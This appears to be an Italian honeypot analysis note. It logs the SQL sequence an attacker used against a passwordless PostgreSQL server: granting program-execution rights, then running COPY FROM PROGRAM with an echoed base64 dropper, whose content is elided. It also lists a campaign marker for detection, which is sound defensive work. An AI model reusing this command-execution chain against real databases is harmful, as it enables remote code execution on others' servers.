# Catena SQL, in ordine

Query osservate il `2026-12-08` da `154.16.112[.]232`, utente `postgres` senza password. `<HEX32>` è un nome di tabella casuale di 32 caratteri esadecimali, diverso a ogni tentativo.

## A. Primo contatto (`08:51`)
```sql
GRANT pg_execute_server_program TO postgres;   -- permesso di lanciare programmi dal server
SET datestyle TO 'ISO';
```

## B. Secondo tentativo (`10:03`)
```sql
SET datestyle TO 'ISO';
BEGIN;
SELECT version();                              -- l'honeypot risponde x86_64
DROP TABLE IF EXISTS _<HEX32>;
CREATE TABLE _<HEX32>(cmd_output text);
COPY _<HEX32> FROM PROGRAM 'env e5a268f2ed486f16a51ffb43329ca019=1 echo <base64 dello script> ...';
DROP TABLE _<HEX32>;
```
La query di `COPY` è arrivata troncata: nessun sample.

## C. Tentativo riuscito (`19:28`)
```sql
GRANT pg_execute_server_program TO postgres;
-- nuova connessione
BEGIN;
SELECT version();
DROP TABLE IF EXISTS _<HEX32>;
CREATE TABLE _<HEX32>(cmd_output text);
COPY _<HEX32> FROM PROGRAM 'env e5a268f2ed486f16a51ffb43329ca019=1 echo <base64 dello script> ...';
DROP TABLE _<HEX32>;
```

- Il base64 decodificato è il dropper di [02_dropper.sh](02_dropper.sh), SHA-256 `d5e229be…12365cd`.
- La fine del comando (`| base64 -d | sh` o simile) non è nel log, che tronca le query lunghe.
- La variabile `e5a268f2ed486f16a51ffb43329ca019=1` non è usata dallo script: probabilmente è un marcatore della campagna, utile per il rilevamento.
- Tabella, comando e cancellazione stanno in meno di un secondo: nei log di PostgreSQL resta solo questa sequenza.
